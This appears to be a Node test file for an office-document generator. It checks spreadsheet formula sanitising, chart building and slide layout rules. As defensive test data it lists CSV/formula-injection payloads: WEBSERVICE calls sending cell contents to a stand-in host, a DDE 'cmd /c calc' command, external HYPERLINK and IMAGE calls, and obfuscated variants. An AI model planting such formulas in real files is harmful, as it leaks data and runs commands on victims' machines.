/* node --test desktop/test */
"use strict";
const test = require("node:test");
const assert = require("node:assert/strict");
const { plan, cell, chart, appFor } = require("../desk-office");

test("cells: numbers stay numbers, sums work, anything that reaches outside becomes text", () => {
  assert.equal(cell("42.5"), 42.5);
  assert.equal(cell("007"), "007");
  for (const ok of ["=SUM(B2:B9)", '=IF(A1>3,"yes (really)","no")', "=B2*1.18", "=Sales!B2+1"]) assert.equal(cell(ok, { sheet: true }), ok);
  for (const bad of ['=WEBSERVICE("http://x/"&A1)', "=cmd|' /c calc'!A0", '=HYPERLINK("http://x",1)', "='[other.xlsx]S'!A1", "@SUM(1)", "+1+cmd", '=IMAGE ("http://x")', "=IF(1,WEBSERVICE (A1))", "=_xlfn.WEBSERVICE(A1)"]) {
    assert.equal(cell(bad, { sheet: true }), `'${bad}`, bad);
  }
  assert.equal(cell("='Plan 2026'!B2*2", { sheet: true }), "='Plan 2026'!B2*2");
  for (const hidden of [`=IF(1,'a"b'!C5,0)+WEBSERVICE("http://x/?"&A1)`, `='a"'!A1+WEBSERVICE("x")`, `=SUM('[o.xlsx]S'!A1)`, `=SUM("a)`, `=IF(1,'it''s"'!A1)&WEBSERVICE("x")`]) {
    assert.equal(cell(hidden, { sheet: true }), `'${hidden}`, hidden);
  }
  assert.equal(plan("workbook", { sheets: [{ name: `a"b'c`, rows: [["x"]] }] }).sheets[0].name, "a b c");
  for (const f of ["a.csv", "a.rtf", "a.doc", "a.xls"]) assert.equal(appFor(f), undefined, f);
});

test("charts need a number for every label", () => {
  const c = chart({ kind: "line", labels: ["Jan", "=1+1"], series: [{ name: "A", values: [1, "2"] }, { values: [3, 4] }] });
  assert.deepEqual(c.rows.map((r) => r.cells), [["", "A", "Series 2"], ["'Jan", 1, 3], ["'=1+1", 2, 4]]);
  assert.equal(chart({ kind: "3d-rocket", labels: ["a"], values: [1] }).kind, "column");
  assert.throws(() => chart({ labels: ["a", "b"], values: [1] }), /one value/);
  assert.throws(() => chart({ labels: ["a"], values: [null] }), /numbers/);
});

test("designed slides: known layouts only, text that fits, and pictures through the file rules", () => {
  const one = (s) => plan("slides", { slides: [{ title: "T", ...s }] }, (f) => `C:\\ok\\${f}`).slides[0];
  assert.equal(one({ layout: "cover", image: "x.png" }).image, "C:\\ok\\x.png");
  assert.deepEqual(one({ layout: "close", images: ["a.png", "b.png"] }).images, ["C:\\ok\\a.png", "C:\\ok\\b.png"]);
  assert.deepEqual(one({ layout: "words", items: ["Excel", { name: "Mail", lit: false }] }).items.map((i) => i.lit), [true, false]);
  assert.equal(one({ layout: "number", number: 91, moments: [{ name: "A", at: 0 }, { name: "B", at: 3 }] }).number, "91");
  for (const layout of ["constructor", "__proto__", "poster"]) assert.throws(() => one({ layout }), /layout is one of/);
  assert.throws(() => one({ layout: "cover", title: "x".repeat(41) }), /holds 40 letters/);
  assert.throws(() => one({ layout: "steps", items: Array(5).fill({ name: "a" }) }), /At most 4/);
  assert.throws(() => one({ layout: "number" }), /needs number/);
  assert.throws(() => one({ layout: "words", items: Array(20).fill("PowerPoint") }), /Too many words/);
  assert.throws(() => one({ layout: "graph" }), /needs chart/);
  assert.throws(() => one({ layout: "number", number: 1, moments: [{ name: "A", at: 5 }, { name: "B", at: 3 }] }), /in order/);
  assert.throws(() => one({ layout: "number", number: 1, moments: [{ name: "A" }] }), /in order/);
  assert.throws(() => plan("slides", { slides: [{ layout: "cover", title: "T", image: "keys.env" }] }, () => { throw new Error("never opens"); }), /never opens/);
});

test("plans are cleaned, and pictures go through the file rules", () => {
  const p = plan("slides", { accent: "#b9a5ff", slides: [{ title: "Hi", image: "x.png" }] }, (f) => `C:\\ok\\${f}`);
  assert.equal(p.accent, "B9A5FF");
  assert.equal(p.slides[0].image, "C:\\ok\\x.png");
  assert.throws(() => plan("slides", { slides: [{ image: "keys.env" }] }, () => { throw new Error("never opens"); }), /never opens/);
  assert.throws(() => plan("slides", { slides: [] }), /at least one/);
  assert.throws(() => plan("slides", { slides: [{ bullets: Array(9).fill("x") }] }), /8 bullets/);
  assert.equal(plan("workbook", { sheets: [{ name: "a/b:c", rows: [["x"]] }] }).sheets[0].name, "a b c");
  assert.throws(() => plan("workbook", { sheets: [{ name: "A", rows: [[1]] }, { name: "a", rows: [[1]] }] }), /Two sheets/);
  assert.equal(appFor("C:\\a\\b.PPTX"), "PowerPoint");
  assert.equal(appFor("a.txt"), undefined);
});
